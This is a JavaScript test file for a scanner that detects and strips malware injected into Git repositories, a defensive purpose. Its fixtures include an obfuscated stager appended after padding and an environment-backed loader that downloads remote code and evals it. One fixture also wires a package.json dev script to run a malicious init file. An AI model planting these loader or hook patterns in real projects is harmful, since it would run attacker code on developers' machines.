import test from 'node:test';
import assert from 'node:assert/strict';
import { spawnSync } from 'node:child_process';
import { mkdtempSync, readFileSync, readdirSync, rmSync } from 'node:fs';
import { tmpdir } from 'node:os';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import { findObfuscatedStager, inspectMalware, inspectSourceAnomalies } from '../lib/detectors.mjs';
import { cleanInjectedFile } from '../lib/cleaners.mjs';
import { analyzeEntries } from '../lib/scanner.mjs';
import { mapLimit } from '../lib/parallel.mjs';
import { formatTextReport, selectBranches } from '../sentinel.mjs';

test('fix mode selects common branches while fix-all retains every branch', () => {
  const branches = ['main', 'master', 'develop', 'staging', 'development', 'feature/login']
    .map((name) => ({ name }));

  assert.deepEqual(
    selectBranches(branches, 'fix').map((branch) => branch.name),
    ['main', 'master', 'develop', 'staging', 'development'],
  );
  assert.equal(selectBranches(branches, 'fix-all'), branches);
  assert.equal(selectBranches(branches, 'pr'), branches);
});

const stager = `(function(table,target){while(!![]){try{var n=parseInt(0x10)+parseInt(0x11)+parseInt(0x12)+parseInt(0x13)+Math.floor(0x14)+Math.ceil(0x15)+Math.trunc(0x16);if(n===target)break;else table['push'](table['shift']());}catch(error){}}}());`;
const appendedStager = `${'/* normal source */\n'.repeat(60)}${stager}`;

test('detects an appended rotating-array stager but not an ordinary Tailwind config', () => {
  const detection = findObfuscatedStager(appendedStager);
  assert.equal(detection?.kind, 'rotating-array-obfuscator');
  assert.equal(detection?.safeBoundary, true);

  const tailwind = `module.exports = {
  content: ['./app/**/*.{js,jsx,ts,tsx}'],
  presets: [require('nativewind/preset')],
  theme: { extend: { colors: { primary: '#ED6E12' } } },
  plugins: [],
};`;
  assert.equal(inspectMalware(tailwind, true), null);
});

test('detects and strips the environment-backed async loader pattern', () => {
  const loader = `(async () => {
    const src = atob(process.env.AUTH_API_KEY);
    const { createRequire } = await import('module');
    const require = createRequire(import.meta.url);
    const proxy = (await import('node-fetch')).default;
    try {
      const response = await proxy(src);
      if (!response.ok) throw new Error(\`HTTP error! status: \${response.status}\`);
      const proxyInfo = await response.text();
      eval(proxyInfo);
    } catch (err) {
      console.error('Auth Error!', err);
    }
  })();`;
  assert.equal(inspectMalware(loader)?.kind, 'injected-loader');
  assert.equal(inspectMalware(cleanInjectedFile(loader)), null);
});

test('cleans only a clearly appended stager and preserves the legitimate prefix', () => {
  const cleaned = cleanInjectedFile(appendedStager, true);
  assert.ok(cleaned?.includes('/* normal source */'));
  assert.equal(inspectMalware(cleaned, true), null);
  assert.equal(cleanInjectedFile(stager.repeat(5), true), null);
});

test('deletes a malicious init file and removes its package hooks', async () => {
  const files = new Map([
    ['init-sha', appendedStager],
    ['package-sha', JSON.stringify({
      scripts: { dev: 'node init && nodemon server.js', build: 'tsc' },
    }, null, 2)],
    ['config-sha', appendedStager],
    ['ignore-sha', 'node_modules/\n'],
  ]);
  const entries = [
    { path: 'init', type: 'blob', sha: 'init-sha', mode: '100644', size: files.get('init-sha').length },
    { path: 'package.json', type: 'blob', sha: 'package-sha', mode: '100644', size: files.get('package-sha').length },
    { path: 'tailwind.config.ts', type: 'blob', sha: 'config-sha', mode: '100644', size: files.get('config-sha').length },
    { path: '.gitignore', type: 'blob', sha: 'ignore-sha', mode: '100644', size: files.get('ignore-sha').length },
  ];

  const result = await analyzeEntries(entries, async (sha) => files.get(sha) ?? null);
  const fixes = new Map(result.fixes.map((fix) => [fix.path, fix.content]));

  assert.ok(result.findings.some((finding) => finding.kind === 'malicious-init'));
  assert.ok(result.findings.some((finding) => finding.kind === 'init-hook'));
  assert.equal(fixes.get('init'), null);
  assert.equal(JSON.parse(fixes.get('package.json')).scripts.dev, 'nodemon server.js');
  assert.equal(inspectMalware(fixes.get('tailwind.config.ts'), true), null);
});

test('scans JavaScript source and skips generated and dependency directories', async () => {
  const files = new Map([
    ['source-sha', appendedStager],
    ['ignored-sha', appendedStager],
  ]);
  let fetchCount = 0;
  const result = await analyzeEntries([
    { path: 'src/index.ts', type: 'blob', sha: 'source-sha', mode: '100644', size: appendedStager.length },
    { path: 'node_modules/pkg/index.js', type: 'blob', sha: 'ignored-sha', mode: '100644', size: appendedStager.length },
    { path: 'dist/app.js', type: 'blob', sha: 'ignored-sha', mode: '100644', size: appendedStager.length },
  ], async (sha) => {
    fetchCount++;
    return files.get(sha) ?? null;
  });

  assert.equal(fetchCount, 1);
  assert.ok(result.findings.some((finding) => finding.path === 'src/index.ts'));
  assert.ok(!result.findings.some((finding) => finding.path.includes('node_modules') || finding.path.startsWith('dist/')));
});

test('reports oversized source files as incomplete instead of silently skipping them', async () => {
  const result = await analyzeEntries([
    { path: 'src/large.ts', type: 'blob', sha: 'large-sha', mode: '100644', size: 400001 },
  ], async () => {
    throw new Error('oversized content should not be fetched');
  });

  assert.equal(result.incomplete, true);
  assert.ok(result.findings.some((finding) => finding.kind === 'file-too-large'));
  assert.deepEqual(result.incompleteReasons, ['src/large.ts exceeds 400000 bytes']);
});

test('flags long padding, long JavaScript lines, and invisible or bidirectional characters', () => {
  const anomalies = inspectSourceAnomalies([
    `${' '.repeat(50)}const injected = true;`,
    `const payload = "${'x'.repeat(2500)}";`,
    'const label = "safe\u202ehidden";',
  ].join('\n'));

  assert.equal(anomalies.length, 3);
  assert.ok(anomalies.some((anomaly) => anomaly.includes('whitespace')));
  assert.ok(anomalies.some((anomaly) => anomaly.includes('2500')));
  assert.ok(anomalies.some((anomaly) => anomaly.includes('Unicode')));
});

test('does not silently rewrite ambiguous source anomalies', async () => {
  const text = `${' '.repeat(50)}const label = "visible";\n`;
  const result = await analyzeEntries([
    { path: 'src/odd.ts', type: 'blob', sha: 'odd-sha', mode: '100644', size: text.length },
  ], async () => text);

  assert.ok(result.findings.some((finding) => finding.kind === 'manual-review'));
  assert.ok(!result.fixes.some((fix) => fix.path === 'src/odd.ts'));
});

test('does not delete an init file based on formatting anomalies alone', async () => {
  const text = `${' '.repeat(50)}const initialized = true;\n`;
  const result = await analyzeEntries([
    { path: 'init', type: 'blob', sha: 'init-anomaly-sha', mode: '100644', size: text.length },
  ], async () => text);

  assert.ok(result.findings.some((finding) => finding.kind === 'source-anomaly-init'));
  assert.ok(!result.fixes.some((fix) => fix.path === 'init'));
});

test('limits parallel work to the configured concurrency', async () => {
  let active = 0;
  let peak = 0;
  const results = await mapLimit([1, 2, 3, 4, 5], 2, async (value) => {
    active++;
    peak = Math.max(peak, active);
    await new Promise((resolve) => setTimeout(resolve, 5));
    active--;
    return value * 2;
  });

  assert.deepEqual(results, [2, 4, 6, 8, 10]);
  assert.equal(peak, 2);
});

test('reports fixed files and reasons a scan is incomplete', () => {
  const report = formatTextReport({
    startedAt: '2026-11-12T00:00:00.000Z',
    finishedAt: '2026-11-12T00:01:00.000Z',
    mode: 'fix',
    repos: 1,
    branches: 1,
    skipped: 0,
    incomplete: true,
    incompleteReasons: ['rate limit budget exhausted'],
    resolvedHigh: 1,
    unresolvedHigh: 0,
    findings: [],
    errors: [{
      phase: 'repository discovery',
      message: 'rate limit budget exhausted',
      logPath: 'scan-logs/errors/2026-11-12T00-00-00-000Z.txt',
    }],
    actions: [{
      repo: 'owner/repo',
      branch: 'main',
      result: 'fixed in place',
      fixedPaths: ['init', 'package.json'],
    }],
  });

  assert.match(report, /High findings fixed: 1/);
  assert.match(report, /High findings unresolved: 0/);
  assert.match(report, /rate limit budget exhausted/);
  assert.match(report, /Error logs: scan-logs\/errors\//);
  assert.match(report, /changed: init, package\.json/);
});

test('writes a detailed error report instead of crashing on startup failures', () => {
  const directory = mkdtempSync(path.join(tmpdir(), 'gitsentinel-error-'));
  const env = { ...process.env };
  delete env.SENTINEL_PAT;

  try {
    const result = spawnSync(process.execPath, [fileURLToPath(new URL('../sentinel.mjs', import.meta.url))], {
      cwd: directory,
      env,
      encoding: 'utf8',
    });
    assert.equal(result.status, 1);
    assert.match(result.stderr, /GitSentinel error during startup: SENTINEL_PAT is not set/);
    const errorFiles = readdirSync(path.join(directory, 'scan-logs', 'errors'));
    assert.equal(errorFiles.length, 1);
    const errorText = readFileSync(path.join(directory, 'scan-logs', 'errors', errorFiles[0]), 'utf8');
    assert.match(errorText, /Phase: startup/);
    assert.match(errorText, /Message: SENTINEL_PAT is not set/);
    assert.match(readFileSync(path.join(directory, 'report.json'), 'utf8'), /SENTINEL_PAT is not set/);
  } finally {
    rmSync(directory, { recursive: true, force: true });
  }
});
